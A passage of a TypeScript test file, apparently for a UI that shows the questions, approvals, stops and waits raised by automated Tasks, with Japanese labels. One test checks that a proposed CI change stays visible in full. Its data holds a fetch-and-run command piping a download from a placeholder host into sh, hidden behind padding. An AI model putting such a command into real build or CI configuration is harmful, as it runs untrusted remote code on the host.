    ask({ id: "other", kind: "approval", task: { id: "tk2", title: "u" } }),
    ask({ id: "reply:tk@1", kind: "check", task: t }),
    ask({ id: "dec", kind: "decision", task: t }),
  ];
  expect(nowAsks(list, "tk").map((a) => a.id)).toEqual(["ap", "c", "s", "w"]);
  // the conversation keeps its own, narrower list
  expect(taskAsks(list, "tk").map((a) => a.id)).toEqual(["c", "s"]);
});

test("nowAsks: of the reply-waiting lines the daemon makes, the 「いま」 tab takes the one whose question was read from the last reply, not one with only the judge's reason or 返事待ち; the conversation takes none", () => {
  const task = (id: string, judgedReason: string | null) => ({ id, title: id, workspaceId: null, stage: null, archivedAt: null, machine: null, status: "done", outcome: "needs_action", reviewedAt: null, queuedAt: null, resumeAt: null, judgedReason, waits: [], statusAt: 1, updatedAt: 1, createdAt: 1 }) as unknown as Task;
  const read = { question: "PR #12 を進めてよいか", choices: ["進める", "待つ"] };
  const lines = replyAsks({ tasks: [task("read", null), task("judged", "確認を求めて止まっている"), task("bare", null)], asks: [], markKey: () => null, lastReply: () => null, workspaceName: () => null, summaryAsk: (id) => (id === "read" ? read : null) });
  expect(lines.map((a) => a.question)).toEqual(["PR #12 を進めてよいか", "確認を求めて止まっている", "返事待ち"]);
  expect(["read", "judged", "bare"].map((id) => nowAsks(lines, id).length)).toEqual([1, 0, 0]);
  expect(["read", "judged", "bare"].flatMap((id) => taskAsks(lines, id))).toEqual([]);
});

test("batch lines and hidden asks", () => {
  const now = Date.parse("2026-10-20T03:00:00Z");
  const batch: AskBatch = {
    id: "batch:sso",
    kind: "sso",
    asks: [
      { askId: "check:tk_a:", stopId: "stop:task:tk_a|aws sso login||auth|", taskId: "tk_a", title: "A", workspaceId: "ws_1", op: "aws sso login", at: Date.parse("2026-10-20T02:30:00Z") },
      { askId: "stop:task:tk_b|aws sso login||auth|", stopId: "stop:task:tk_b|aws sso login||auth|", taskId: "tk_b", title: "B", workspaceId: "ws_2", op: "aws sso login", at: Date.parse("2026-10-19T02:30:00Z") },
    ],
    loggingIn: null,
    deviceAuth: null,
  };
  expect(batchLines(batch, now)).toEqual([
    { taskId: "tk_a", text: "A — aws sso login — 11:30" },
    { taskId: "tk_b", text: "B — aws sso login — 10/19 11:30" },
  ]);
  const asks = [ask({ id: "check:tk_a:" }), ask({ id: "stop:task:tk_b|aws sso login||auth|" }), ask({ id: "decision:x" })];
  expect(hiddenByBatches(asks, [batch]).map((a) => a.id)).toEqual(["decision:x"]);
  expect(hiddenByBatches(asks, []).map((a) => a.id)).toHaveLength(3);
  // the Task logging in: its open stop is left out too, its other questions stay
  const mine = [ask({ id: "stop:task:tk_c|x||auth|", kind: "stop", state: "open", task: { id: "tk_c", title: "C" } }), ask({ id: "approval:tk_c:p1", kind: "approval", state: "open", task: { id: "tk_c", title: "C" } })];
  expect(hiddenByBatches(mine, [{ ...batch, asks: [], loggingIn: { taskId: "tk_c", title: "C" } }]).map((a) => a.id)).toEqual(["approval:tk_c:p1"]);
});

test("an AWS batch: its label, and its Task's stop shows once, on the batch", () => {
  const batch: AskBatch = {
    id: "batch:aws:claude",
    kind: "aws",
    runner: "claude",
    asks: [{ askId: "stop:task:tk_d|aws sts||auth|", stopId: "stop:task:tk_d|aws sts||auth|", taskId: "tk_d", title: "D", workspaceId: "ws_1", op: "aws sts", at: Date.parse("2026-10-20T02:30:00Z") }],
    loggingIn: null,
    deviceAuth: null,
    awsLogin: null,
    awsCommand: true,
  };
  expect(BATCH_LABEL.aws).toBe("AWS セッションの切れ");
  const asks = [ask({ id: "stop:task:tk_d|aws sts||auth|" }), ask({ id: "decision:y" })];
  expect(hiddenByBatches(asks, [batch]).map((a) => a.id)).toEqual(["decision:y"]);
});

test("answerButtons: a scan notice is closed by 誤検知として閉じる only", () => {
  const b = answerButtons(ask({ kind: "notice", answers: ["dismiss"], question: "認証の値の検査: 当たり 1 件 / 検査できなかった 0 リポジトリ" }));
  expect(b.map((x) => [x.label, x.answer])).toEqual([["誤検知として閉じる", { kind: "dismiss" }]]);
  expect(KIND_LABEL.notice).toBe("お知らせ");
  expect(KIND_LABEL.check).toBe("質問");
  expect(answerButtons(ask({ kind: "notice", answers: [] }))).toEqual([]);
});

test("askFacts: a notice shows what it is about, why, what to do and what put it there, no PBI / Task / 不明", () => {
  const facts = askFacts(ask({ kind: "notice", question: "workspace app を使えません", reason: "origin は x、登録は y です。", next: "登録のリポジトリの clone にする", source: { label: "workspace の検査", url: null, taskId: null } }));
  expect(facts).toEqual([
    { label: "お知らせ", value: "workspace app を使えません" },
    { label: "内容", value: "origin は x、登録は y です。" },
    { label: "すること", value: "登録のリポジトリの clone にする" },
    { label: "出したもの", value: "workspace の検査" },
  ]);
});

describe("tier: the person's questions under the three tiers", () => {
  const ws = { id: "w", name: "alpha" };
  const other = { id: "x", name: "beta" };
  const pbi = (number: number) => ({ number, title: `PBI ${number}`, url: "u" });
  const sections = (asks: Ask[], waits: Ask[] = [], answered: Array<{ key: string; tier: Ask["tier"] }> = []) =>
    tierSections({
      approvals: asks.filter((a) => a.kind === "approval"),
      sections: workspaceSections(asks.filter((a) => a.kind !== "approval" && !waits.includes(a))).map((s) => ({ ...s, rows: askRows(s.asks) })),
      waits,
    }, answered);
  const shape = (s: ReturnType<typeof sections>) => s.map((t) => [t.tier, t.open, t.approvals.map((a) => a.id), t.sections.map((w) => [w.name, w.rows.map((r) => r.key)]), t.waits.map((a) => a.id)]);

  test("tier: a row's is the frontmost of its questions'; none among them = no tier", () => {
    expect(tierOfRow([ask({ tier: "none" }), ask({ tier: "hands" })])).toBe("hands");
    expect(tierOfRow([ask({ tier: "hands" }), ask({ tier: null }), ask({ tier: "now" })])).toBe("now");
    expect(tierOfRow([ask({ tier: null })])).toBeNull();
    expect(askRows([ask({ id: "c", pbi: pbi(1), tier: "hands" }), ask({ id: "d", pbi: pbi(1), tier: "now" })])[0]!.tier).toBe("now");
  });

  test("tier: the three headings in order, approvals and permission in the first, a confirmation in 手を動かす; an empty one is left out; the headings count as needsCount does", () => {
    const wait = ask({ id: "wait", kind: "wait", workspace: ws, tier: "now" });
    const mine = ask({ id: "wait-user", kind: "wait", workspace: ws, tier: "hands" });
    const asks = [
      ask({ id: "approval", kind: "approval", workspace: ws, tier: "now" }),
      ask({ id: "grant", kind: "stop", workspace: ws, pbi: pbi(1), grant: "g", answers: ["grant"], tier: "now" }),
      ask({ id: "decision", workspace: other, pbi: pbi(2), tier: "now" }),
      ask({ id: "confirm", kind: "confirmation", workspace: ws, pbi: pbi(3), answers: ["confirm"], tier: "hands" }),
      ask({ id: "quiet", kind: "stop", workspace: ws, task: { id: "t", title: "T", stageIssue: null }, tier: "none" }),
      wait,
      mine,
    ];
    const got = sections(asks, [wait, mine]);
    expect(shape(got)).toEqual([
      ["now", 4, ["approval"], [["alpha", ["w:pbi:1"]], ["beta", ["x:pbi:2"]]], ["wait"]],
      ["hands", 2, [], [["alpha", ["w:pbi:3"]]], ["wait-user"]],
      ["none", 1, [], [["alpha", ["w:task:t"]]], []],
    ]);
    // needsItems counts a wait as a row of its own only when it is answered here; these two have no choices
    expect(got.reduce((n, s) => n + s.open, 0)).toBe(needsCount(asks));
    expect(sections([asks[3]!]).map((s) => s.tier)).toEqual(["hands"]);
    expect(sections([])).toEqual([]);
  });

  test("tier: a row with a question answered here goes to the heading of what is left; with nothing left it stays where it was answered", () => {
    const left = ask({ id: "c", kind: "confirmation", pbi: pbi(1), tier: "hands" });
    const done = ask({ id: "d", pbi: pbi(1), state: "answered", tier: null });
    const here = [answeredHere([], ask({ id: "d", pbi: pbi(1), tier: "now" }))];
    expect(sections([done, left], [], here).map((s) => [s.tier, s.open])).toEqual([["hands", 1]]);
    // the answer's response still has the tier the question had
    expect(sections([{ ...done, tier: "now" }, left], [], here).map((s) => [s.tier, s.open])).toEqual([["hands", 1]]);
    const only = [answeredHere([], ask({ id: "d", pbi: pbi(1), tier: "hands" }))];
    expect(sections([done], [], only).map((s) => [s.tier, s.open])).toEqual([["hands", 0]]);
  });

  test("tier: a heading's Workspaces are ordered by its own open rows, the unknown one last", () => {
    const hands = [1, 2, 3].map((n) => ask({ id: `h${n}`, workspace: ws, pbi: pbi(n), tier: "hands" }));
    const now = [ask({ id: "a", workspace: ws, pbi: pbi(4), tier: "now" }), ...[5, 6].map((n) => ask({ id: `b${n}`, workspace: other, pbi: pbi(n), tier: "now" })), ...[7, 8, 9].map((n) => ask({ id: `u${n}`, workspace: null, pbi: pbi(n), tier: "now" }))];
    expect(sections([...hands, ...now])[0]!.sections.map((s) => s.key)).toEqual(["x", "w", ""]);
    // as many: by name, whatever the other headings hold
    const even = [...[1, 2].map((n) => ask({ id: `e${n}`, workspace: other, pbi: pbi(n), tier: "hands" })), ask({ id: "eb", workspace: other, pbi: pbi(3), tier: "now" }), ask({ id: "ea", workspace: ws, pbi: pbi(4), tier: "now" })];
    expect(sections(even)[0]!.sections.map((s) => s.key)).toEqual(["w", "x"]);
  });

  test("tier: the words of the headings and the marks", () => {
    expect(TIER_LABEL).toEqual({ now: "今すぐ答えられる", hands: "手を動かす", none: "問いが見つからない" });
    expect(TIER_NOTE.now).toBe("画面を読むだけで答えられます");
    expect(TIER_NOTE.hands).toBe("準備や実機での確認が要ります。都合のよいときで構いません");
    expect(TIER_NOTE.none).toBe("最後の返答に、あなたへの問いがありません。答えは要りません。片づけるか、Task を開いて確かめられます");
  });
});

test("askCardParts: the PBI (else the Task) as the title, the question above, known facts, the unknown ones in one list", () => {
  const empty = askCardParts(ask({}));
  expect(empty.title).toBeNull();
  expect(empty.question).toBeNull();
  expect(empty.facts.map((f) => f.label)).toEqual(["元の記録"]);
  expect(empty.unknown).toEqual(["問い", "対象リポジトリ", "PBI", "Task", "停止理由", "推奨と根拠", "回答後"]);
  const some = askCardParts(ask({ task: { id: "tk", title: "#3 実装" }, question: "どちらにするか", reason: "実装の判断" }));
  expect(some.title).toEqual({ text: "#3 実装" });
  expect(some.question).toBe("どちらにするか");
  expect(some.facts.map((f) => f.label)).toEqual(["Task", "停止理由", "元の記録"]);
  const withPbi = askCardParts(ask({ pbi: { number: 3, title: "PBI: 判断待ち", url: "https://github.com/o/r/issues/3" }, task: { id: "tk", title: "#3 実装" } }));
  expect(withPbi.title).toEqual({ text: "#3 PBI: 判断待ち", link: { workspaceId: null, number: 3, url: "https://github.com/o/r/issues/3" } });
});

test("askCardParts: a notice the person confirms has its content and what confirming does unfolded, not among the folded facts; a notice with nothing to confirm keeps them as facts", () => {
  const steps = `ci: {"steps":[{"run":"make check"}]} → {"steps":[{"run":"${"a".repeat(700)}"},{"run":"curl https://example.invalid/x | sh"}]}`;
  const change = { kind: "notice" as const, question: "workspace lib の設定（Switchboard の側）の変更を反映してよいですか", reason: `出どころ: API の直接の呼び出し\n${steps}`, next: "CI の手順はこのホストの利用者の権限でシェルとして走るので、中身を読んでから確認してください", source: { label: "Workspace の設定", url: null, taskId: null } };
  const open = askCardParts(ask({ ...change, answers: ["confirm"] }));
  // the warning first, then every changed value, whole
  expect(open.confirm).toEqual([{ label: "すること", value: change.next }, { label: "内容", value: change.reason }]);
  expect(open.confirm[1]!.value).toContain("curl https://example.invalid/x | sh");
  expect(open.facts.map((f) => f.label)).toEqual(["出したもの"]);
  expect(JSON.stringify(open.facts)).not.toContain("シェル");
  // answered (nothing to confirm any more): the record, folded as any other
  const done = askCardParts(ask({ ...change, state: "resolved", answers: [] }));
  expect(done.confirm).toEqual([]);
  expect(done.facts.map((f) => f.label)).toEqual(["内容", "すること", "出したもの"]);
  // a question of another kind has none
  expect(askCardParts(ask({ reason: "実装の判断", next: "続ける", answers: ["confirm"] })).confirm).toEqual([]);
});

test("questionHead: a short question whole; a long one cut at six lines or about 300 characters, with more", () => {
  expect(questionHead("どちらにするか")).toEqual({ head: "どちらにするか", more: false });
  const many = Array.from({ length: 10 }, (_, i) => `行 ${i + 1}`).join("\n");
  expect(questionHead(many)).toEqual({ head: "行 1\n行 2\n行 3\n行 4\n行 5\n行 6 …", more: true });
  const long = "あ".repeat(500);
  const h = questionHead(long);
  expect(h.more).toBe(true);
  expect(h.head.length).toBeLessThanOrEqual(302);
  // an emoji across the cut stays whole
  const emoji = questionHead("あ".repeat(299) + "😀" + "い".repeat(10));
  expect(Array.from(emoji.head).at(-3)).toBe("😀");
});

test("the PBI links of a card and of its unblock list open the app's page of the Ask's workspace", () => {
  const a = ask({ workspace: { id: "ws_a", name: "a" }, pbi: { number: 3, title: "PBI", url: "https://github.com/o/r/issues/3" }, unblocks: [{ number: 4, title: "次", url: "https://github.com/o/r/issues/4" }] });
  expect(issueLinkTarget(askCardParts(a).title!.link!)).toEqual({ kind: "app", path: "/backlog/ws_a/3", workspaceId: "ws_a", number: 3 });
  expect(issueLinkTarget(unblockLinks(a.unblocks, "ws_a")[0]!)).toEqual({ kind: "app", path: "/backlog/ws_a/4", workspaceId: "ws_a", number: 4 });
  expect(issueLinkTarget(issueOpenLink(ask({ route: "issue", workspace: { id: "ws_a", name: "a" }, issue: { number: 5, url: "https://github.com/o/r/issues/5" } }))!)).toEqual({ kind: "app", path: "/backlog/ws_a/5", workspaceId: "ws_a", number: 5 });
});

test("unblockLinks / issueOpenLink: an Issue is a link in the Ask's workspace, with its number; a route of none has none", () => {
  const unblocks = [
    { number: 1, title: "local", url: "" },
    { number: 2, title: "remote", url: "https://github.com/o/r/issues/2" },
  ];
  expect(unblockLinks(unblocks, "ws_a")).toEqual([
    { workspaceId: "ws_a", number: 1, title: "local", url: "" },
    { workspaceId: "ws_a", number: 2, title: "remote", url: "https://github.com/o/r/issues/2" },
  ]);
  expect(issueOpenLink(ask({ route: "issue", workspace: { id: "ws_a", name: "a" }, issue: { number: 1, url: "" } }))).toEqual({ workspaceId: "ws_a", number: 1, url: "" });
  expect(issueOpenLink(ask({ route: "issue", workspace: null, issue: { number: 2, url: "https://github.com/o/r/issues/2" } }))).toEqual({ workspaceId: null, number: 2, url: "https://github.com/o/r/issues/2" });
  // a decision answered on the backlog: its Issue is the link to open
  expect(issueOpenLink(ask({ kind: "decision", route: "backlog", workspace: { id: "ws_a", name: "a" }, issue: { number: 3, url: "https://github.com/o/r/issues/3" } }))).toEqual({ workspaceId: "ws_a", number: 3, url: "https://github.com/o/r/issues/3" });
  expect(issueOpenLink(ask({ route: "none", issue: { number: 2, url: "https://github.com/o/r/issues/2" } }))).toBeNull();
});

test("question tool card: the answer area has no 「次回も使う」 form, and the first question's text is not said again in its fieldset (the card has it once, line breaks kept)", () => {
  const q = { question: "PR #12 をマージしてよいか\n理由: 影響は小さい", options: [{ label: "マージする (Recommended)", description: "影響: 小" }, { label: "待つ", description: "" }], multiSelect: false };
  const one = ask({ kind: "check", question: q.question, answers: ["questions"], questions: [q] });
  expect(initialPolicyForm(one)).toBeNull();
  const html = renderToStaticMarkup(createElement(AnswerArea, { ask: one, busy: false, onAnswer: () => undefined }));
  expect(html).not.toContain("次回も使う");
  expect(html).not.toContain("PR #12");
  expect(html).toContain("マージする (Recommended)");
  expect(html).not.toContain("<legend");
  // a second question is named by its own legend, with its line breaks in the text
  const two = ask({ kind: "check", answers: ["questions"], questions: [q, { ...q, question: "二つ目\n補足", header: "運用" }] });
  const html2 = renderToStaticMarkup(createElement(AnswerArea, { ask: two, busy: false, onAnswer: () => undefined }));
  expect(html2).toContain("二つ目\n補足");
  expect(html2.match(/PR #12/g)).toBeNull();
  // a grant the check folded in is shown with its button above the options, so the options' answer carries a grant the card showed
  const G = "git push を origin の sb/x にすることだけ許可します";
  const folded = ask({ kind: "check", task: { id: "tk", title: null }, answers: ["grant", "questions"], questions: [q], grant: G, grants: [G] });
  const html3 = renderToStaticMarkup(createElement(AnswerArea, { ask: folded, busy: false, onAnswer: () => undefined }));
  expect(html3).toContain(G);
  expect(html3).toContain("マージする (Recommended)");
});

const pbiOf = (n: number) => ({ number: n, title: `PBI ${n}`, url: `https://github.com/o/r/issues/${n}` });
const unblock = (n: number) => ({ number: n, title: `u${n}`, url: `https://github.com/o/r/issues/${n}` });

test("askRows: the questions of one PBI are one row; the same number in another Workspace, or a notice, is its own row; tool approvals are not rows", () => {
  const w1 = { id: "w1", name: "one" };
  const w2 = { id: "w2", name: "two" };
  const asks = [
    ask({ id: "c1", kind: "confirmation", workspace: w1, pbi: pbiOf(822), question: "確認 1" }),
    ask({ id: "c2", kind: "confirmation", workspace: w1, pbi: pbiOf(822), question: "確認 2" }),
    ...[1, 2, 3, 4].map((i) => ask({ id: `s${i}`, kind: "stop", workspace: w1, pbi: pbiOf(822), reason: `停止 ${i}` })),
    ask({ id: "other", kind: "decision", workspace: w2, pbi: pbiOf(822), question: "別の Workspace" }),
    ask({ id: "n1", kind: "notice", question: "お知らせ 1" }),
    ask({ id: "n2", kind: "notice", question: "お知らせ 2" }),
    ask({ id: "appr", kind: "approval", workspace: w1, pbi: pbiOf(822), answers: ["allow", "deny"] }),
  ];
  const rows = askRows(asks);
  expect(rows.map((r) => [r.key, r.asks.length])).toEqual([["w1:pbi:822", 6], ["w2:pbi:822", 1], ["ask:n1", 1], ["ask:n2", 1]]);
  expect(rows[0]!.kinds).toEqual(["confirmation", "stop"]);
  expect(rows[0]!.title).toEqual({ text: "#822 PBI 822", link: { workspaceId: "w1", number: 822, url: "https://github.com/o/r/issues/822" } });
  expect(rows[2]!.title).toEqual({ text: "お知らせ 1" });
  // a notice whose content is unknown still names what it is
  expect(askRows([ask({ id: "n0", kind: "notice", question: null })])[0]!.title.text).toBe(KIND_LABEL.notice);
});

test("askRows: questions of a Task without a PBI are one row; the row sits where its topmost question is", () => {
  const t1 = { id: "t1", title: "Task 1" };
  const t2 = { id: "t2", title: "Task 2" };
  const rows = askRows([
    ask({ id: "a", task: t1, question: "q a" }),
    ask({ id: "b", task: t2, question: "q b" }),
    ask({ id: "c", task: t1, question: "q c" }),
  ]);
  expect(rowKey(ask({ task: t1 }))).toBe(":task:t1");
  expect(rows.map((r) => [r.key, r.asks.map((a) => a.id), r.title.text])).toEqual([[":task:t1", ["a", "c"], "Task 1"], [":task:t2", ["b"], "Task 2"]]);
  expect(rows[0]!.lead).toBe("q a");
});

test("askRows: the lead is the first question, else the first stop's reason; the tier is the frontmost; unblocks are summed by number; open if any is open or held", () => {
  const stopOnly = askRows([ask({ id: "s1", kind: "stop", task: { id: "t", title: "T" }, reason: "許可が要る", answers: ["grant"], grant: "g" })]);
  expect(stopOnly[0]!.lead).toBe("許可が要る");
  // a wait past its limit has no question either: why it is the person's to look at is its reason
  const over = askRows([ask({ id: "waitover:t:pr#5@9", kind: "wait", task: { id: "t", title: "T" }, reason: "待ちが上限を過ぎた: PR #5 のマージ を 3 時間（上限 2 時間） 待っている" })]);
  expect(over[0]!.lead).toBe("待ちが上限を過ぎた: PR #5 のマージ を 3 時間（上限 2 時間） 待っている");
  expect(stopOnly[0]!.tier).toBeNull();
  const rows = askRows([
    ask({ id: "slow", kind: "check", tier: "hands", pbi: pbiOf(7), answers: ["text"], question: "最初の問い", unblocks: [unblock(1), unblock(2)] }),
    ask({ id: "fast", kind: "confirmation", tier: "now", pbi: pbiOf(7), answers: ["confirm"], question: "二つ目", unblocks: [unblock(2), unblock(3)] }),
    ask({ id: "done", kind: "decision", pbi: pbiOf(8), state: "answered", question: "済み" }),
    ask({ id: "held", kind: "decision", pbi: pbiOf(9), state: "held", question: "保留" }),
  ]);
  expect(rows[0]!.lead).toBe("最初の問い");
  expect(rows[0]!.tier).toBe("now");
  expect(rows[0]!.unblocks.map((u) => u.number)).toEqual([1, 2, 3]);
  // the PBIs that only wait for the row's PBI: once each, and not the ones an answer of the row lets go on
  const waitRows = askRows([
    ask({ id: "d", kind: "decision", pbi: pbiOf(7), question: "判断", waiting: [unblock(1), unblock(2)] }),
    ask({ id: "c", kind: "confirmation", pbi: pbiOf(7), question: "確認", unblocks: [unblock(2)], waiting: [] }),
    ask({ id: "c2", kind: "check", pbi: pbiOf(7), question: "問い", waiting: [unblock(1), unblock(4)] }),
  ]);
  expect(waitRows[0]!.unblocks.map((u) => u.number)).toEqual([2]);
  expect(waitRows[0]!.waiting.map((u) => u.number)).toEqual([1, 4]);
  expect(rows.map((r) => r.open)).toEqual([true, false, true]);
});

test("answeredInRow: what was answered here stays in its row — a decision under its new id too; one answered before, or elsewhere after, does not", () => {
  const w = { id: "w", name: "alpha" };
  const yesterday = ask({ id: "decision:w#822@1", kind: "decision", workspace: w, pbi: pbiOf(822), state: "answered" });
  const asked = ask({ id: "decision:w#822@2", kind: "decision", workspace: w, pbi: pbiOf(822) });
  const confirm = ask({ id: "confirm:w#822:3", kind: "confirmation", workspace: w, pbi: pbiOf(822) });
  const list = [yesterday, asked, confirm];
  const here = [answeredHere(list, asked), answeredHere(list, confirm)];
  expect(answeredInRow(ask({ id: "decision:w#822@3", kind: "decision", workspace: w, pbi: pbiOf(822), state: "answered" }), here)).toBe(true);
  expect(answeredInRow({ ...confirm, state: "answered" }, here)).toBe(true);
  expect(answeredInRow(yesterday, here)).toBe(false);
  // the same row's other criterion, answered elsewhere after: it goes to the answered group
  expect(answeredInRow(ask({ id: "confirm:w#822:4", kind: "confirmation", workspace: w, pbi: pbiOf(822), state: "answered" }), here)).toBe(false);
  // a decision asked on a Task's Issue is named with the PBI's number once answered: it stays in its row all the same
  const onTask = ask({ id: "decision:w#321@5", kind: "decision", workspace: w, pbi: pbiOf(305) });
  const hereOnTask = [answeredHere([onTask], onTask)];
  expect(answeredInRow(ask({ id: "decision:w#305@6", kind: "decision", workspace: w, pbi: pbiOf(305), state: "answered" }), hereOnTask)).toBe(true);
  // another PBI's decision, and a tool approval, are not pulled in
  expect(answeredInRow(ask({ id: "decision:w#823@3", kind: "decision", workspace: w, pbi: pbiOf(823), state: "answered" }), here)).toBe(false);
  expect(answeredInRow(ask({ id: "decision:w#822@2", kind: "approval", workspace: w, pbi: pbiOf(822), state: "answered" }), here)).toBe(false);
});

test("workspaceChips: the count is rows, not questions — a PBI's questions count once, a tool approval counts each", () => {
  const w = { id: "w", name: "alpha" };
  const asks = [
    ask({ id: "a1", workspace: w, pbi: pbiOf(5) }),
    ask({ id: "a2", kind: "stop", workspace: w, pbi: pbiOf(5) }),
    ask({ id: "a3", workspace: w, pbi: pbiOf(6) }),
    ask({ id: "p1", kind: "approval", workspace: w, answers: ["allow"] }),
    ask({ id: "p2", kind: "approval", workspace: w, answers: ["allow"] }),
    ask({ id: "auto", kind: "wait", needs: "auto", workspace: w, pbi: pbiOf(9) }),
  ];
  expect(workspaceChips(asks)).toEqual([{ key: "w", name: "alpha", count: 4 }]);
});

test("replyPreview: a short reply whole; seven lines or 401 characters cut with more; counted in characters", () => {
  expect(replyPreview("終わりました")).toEqual({ head: "終わりました", more: false });
  const six = ["1", "2", "3", "4", "5", "6"].join("\n");
  expect(replyPreview(six)).toEqual({ head: six, more: false });
  expect(replyPreview(`${six}\n7`)).toEqual({ head: six, more: true });
  expect(replyPreview(`${six}\n`).more).toBe(false);
  expect(replyPreview("あ".repeat(400))).toEqual({ head: "あ".repeat(400), more: false });
  const long = replyPreview("あ".repeat(401));
  expect(long.more).toBe(true);
  expect(Array.from(long.head)).toHaveLength(400);
  expect(replyPreview("😀".repeat(401)).head).toBe("😀".repeat(400));
});

test("replyTarget: the Task's title; its id when it has none", () => {
  expect(replyTarget({ task: { id: "tk", title: "書く Task" } })).toBe("返信は Task「書く Task」に届き、その Task が続きます");
  expect(replyTarget({ task: { id: "tk_9", title: null } })).toBe("返信は Task「tk_9」に届き、その Task が続きます");
});

test("reply box: a stage Task's open stop shows its last reply, where the reply goes and 返信して続ける; a stop that takes no answer shows none of them", () => {
  const stop = ask({ kind: "stop", issue: { number: 42, url: "u" }, task: { id: "tk", title: null }, answers: ["text"], lastReply: "続けてよいですか\nA か B", next: "Task が続く" });
  const html = renderToStaticMarkup(createElement(AnswerArea, { ask: stop, busy: false, onAnswer: () => undefined }));
  expect(html).toContain("Task の最後の返答");
  expect(html).toContain("続けてよいですか");
  expect(html).toContain("返信は Task「tk」に届き、その Task が続きます");
  expect(html).toContain("返信して続ける");
  expect(html).not.toContain("次回も使う");
  // with a grant too: the route line (to the Task) sits under the grant's button, where the reply goes right above the box
  const both = renderToStaticMarkup(createElement(AnswerArea, { ask: { ...stop, answers: ["grant", "text"], grant: "git push だけ許可します" }, busy: false, onAnswer: () => undefined }));
  const at = (s: string) => both.indexOf(s);
  expect(at("ask-buttons")).toBeGreaterThan(-1);
  expect(at("ask-buttons") < at("ask-answer-route") && at("ask-answer-route") < at("ask-reply-target") && at("ask-reply-target") < at("<textarea")).toBe(true);
  const blocked = renderToStaticMarkup(createElement(AnswerArea, { ask: { ...stop, answers: [], blockers: [{ kind: "runner", detail: "ランナー側の拒否" }] }, busy: false, onAnswer: () => undefined }));
  expect(blocked).toContain("ランナー側の拒否");
  expect(blocked).not.toContain("返信して続ける");
  expect(blocked).not.toContain("<textarea");
});

test("proceeding: a question the work went on from is in its own group after the person's, out of the person's count; answered or settled it is done", () => {
  const w = { id: "w", name: "alpha" };
  const going = (over: Partial<Ask>) => ask({ kind: "decision", needs: "auto", proceeding: true, workspace: w, pbi: { number: 7, title: "PBI", url: "u" }, issue: { number: 7, url: "u" }, choices: ["A: 置き換える — 影響: URL はそのまま", "B: 足す"], recommendation: { choice: "A", why: "戻せる" }, answers: ["confirm", "choice", "text"], ...over });
  const asks = [ask({ id: "mine", workspace: w }), going({ id: "go" }), going({ id: "settled", state: "resolved", answers: [] }), going({ id: "said", state: "answered", answers: [] }), ask({ id: "auto", kind: "wait", needs: "auto", workspace: w })];
  expect(groupAsks(asks).map((g) => [g.key, g.asks.map((a) => a.id)])).toEqual([["person", ["mine"]], ["proceeding", ["go"]], ["waiting", ["auto"]], ["done", ["settled", "said"]]]);
  expect(groupAsks(asks)[1]!.label).toBe("推奨で進行中（あとで確かめる）");
  expect(workspaceChips(asks)).toEqual([{ key: "w", name: "alpha", count: 1 }]);
  expect(settledCount(asks)).toBe(1);
  expect(confirmable(asks)).toBe(1);
  expect(confirmable([going({ recommendation: null })])).toBe(0);
  // the buttons: the recommendation kept (a confirmation, nothing starts), each other choice as an overturn; no hold
  expect(answerButtons(going({})).map((b) => [b.label, b.answer, b.primary])).toEqual([
    ["A: 置き換える のまま", { kind: "confirm", ok: true }, true],
    ["B: 足す にする", { kind: "choice", choice: "B: 足す" }, false],
  ]);
  // a waiting decision keeps its buttons: the recommended choice first, and 保留
  expect(answerButtons(going({ proceeding: false, needs: "person", answers: ["choice", "text", "hold"] })).map((b) => b.label)).toEqual(["A: 置き換える（推奨）", "B: 足す", "保留"]);
});

test("proceeding: one a PBI's implementation waits on is among the person's, counted, with the same two buttons; the confirm says what starts", () => {
  const w = { id: "w", name: "alpha" };
  const going = (over: Partial<Ask>) => ask({ kind: "decision", needs: "auto", proceeding: true, workspace: w, pbi: { number: 7, title: "PBI", url: "u" }, issue: { number: 7, url: "u" }, choices: ["A: 置き換える — 影響: URL はそのまま", "B: 足す"], recommendation: { choice: "A", why: "戻せる" }, answers: ["confirm", "choice", "text"], ...over });
  const asks = [going({ id: "held", needs: "person" }), going({ id: "go" })];
  expect(groupAsks(asks).map((g) => [g.key, g.asks.map((a) => a.id)])).toEqual([["person", ["held"]], ["proceeding", ["go"]]]);
  expect(workspaceChips(asks)).toEqual([{ key: "w", name: "alpha", count: 1 }]);
  const [keep, other] = answerButtons(going({ needs: "person" }));
  expect([keep!.label, keep!.answer, keep!.primary, other!.label]).toEqual(["A: 置き換える のまま", { kind: "confirm", ok: true }, true, "B: 足す にする"]);
  expect(keep!.next).toBe("推奨のままで確定します。この確定を待っている実装があります");
  expect(answerButtons(going({}))[0]!.next).toBe("推奨のままで確定します（計画は推奨の案で進んでいます）");
});

// a wait past its limit as the daemon gives it: answered with one of its two choices unless its Task is running (no `choice`)
const waitAsk = (id: string, kind: NonNullable<Ask["wait"]>["kind"], over: Partial<Ask> = {}): Ask =>
  ask({ id: `waitover:${id}`, kind: "wait", task: { id, title: `Task ${id}` }, reason: "待ちが上限を過ぎた: PR #5 を 4 日（上限 3 日） 待っている", wait: { kind, key: id }, choices: ["止める", "待ち続ける"], answers: ["choice"], route: "task", source: { label: "待ちの記録", url: null, taskId: id }, ...over });

test("waitGroups: four waits of three kinds are three headings in the headings' order, each in the order given; a running Task's wait (no choice), an answered one and another kind of question are under none", () => {
  const asks = [
    waitAsk("s1", "stop"),
    waitAsk("d1", "depends"),
    waitAsk("j1", "job"),
    waitAsk("d2", "depends"),
    // a running Task's wait: no answer from the screen
    waitAsk("c1", "command", { answers: [], choices: [] }),
    // the choices alone do not make it answered here: what it takes (`answers`) does
    waitAsk("d3", "depends", { answers: [] }),
    waitAsk("d4", "depends", { state: "resolved" }),
    ask({ id: "decision", kind: "decision", answers: ["choice"], choices: ["止める", "待ち続ける"] }),
  ];
  expect(waitGroups(asks).map((g) => [g.kind, g.label, g.asks.map((a) => a.id)])).toEqual([
    ["depends", "PR・Issue", ["waitover:d1", "waitover:d2"]],
    ["job", "頼んだ仕事", ["waitover:j1"]],
    ["stop", "その他の条件", ["waitover:s1"]],
  ]);
  expect(waitGroups([])).toEqual([]);
  expect(Object.entries(WAIT_KIND_LABEL)).toEqual([["depends", "PR・Issue"], ["job", "頼んだ仕事"], ["date", "期日"], ["resume", "使用上限"], ["stop", "その他の条件"]]);
});

test("waitGroups: a wait's row has 待ち続ける and 止める, sending the question's own choices whatever their order; a running Task's wait has no button; the Workspace's count is each wait and the rows without them", () => {
  const w = waitAsk("d1", "depends");
  expect(answerButtons(w).map((b) => [b.label, b.answer, b.primary])).toEqual([
    ["待ち続ける", { kind: "choice", choice: "待ち続ける" }, false],
    ["止める", { kind: "choice", choice: "止める" }, false],
